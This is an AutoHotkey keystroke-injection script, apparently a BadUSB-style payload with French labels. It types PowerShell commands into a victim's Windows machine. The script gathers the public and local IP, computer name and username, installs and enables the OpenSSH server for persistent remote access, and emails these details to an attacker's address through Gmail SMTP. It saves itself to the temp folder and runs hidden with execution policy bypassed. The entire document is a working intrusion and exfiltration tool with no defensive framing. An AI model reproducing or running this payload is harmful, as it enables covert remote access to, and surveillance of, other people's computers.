Sleep, 1000
Send, #r
Sleep, 500
Send, powershell
Send, {Enter}
Sleep, 700

Send, $s='
Send, {Enter}
Send, $pubip = Invoke-RestMethod -Uri "http://ifconfig.me"
Send, {Enter}
Send, $localip = (Get-NetIPAddress -AddressFamily IPv4 ^| Where-Object {{$_.InterfaceAlias -notlike "*Loopback*"}}).IPAddress
Send, {Enter}
Send, Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0 -ErrorAction SilentlyContinue
Send, {Enter}
Send, Start-Service sshd
Send, {Enter}
Send, Set-Service -Name sshd -StartupType Automatic
Send, {Enter}
Send, $body = "Cible en ligne.`nIP publique : $pubip`nIP locale : $localip`nNom : $env:COMPUTERNAME`nUtilisateur : $env:USERNAME"
Send, {Enter}
Send, Send-MailMessage -From "kalinka.spy@domain.com" -To "kalinka.spy@domain.com" -Subject "Connexion SSH ouverte depuis $env:COMPUTERNAME" -Body $body -SmtpServer "smtp.gmail.com" -Port 587 -UseSsl -Credential (New-Object PSCredential("kalinka.spy@domain.com",(ConvertTo-SecureString "monmotdepasse" -AsPlainText -Force)))
Send, {Enter}
Send, ' | Out-File -Encoding ASCII "$env:TEMP\connect.ps1"
Send, {Enter}
Send, powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "$env:TEMP\connect.ps1"
Send, {Enter}
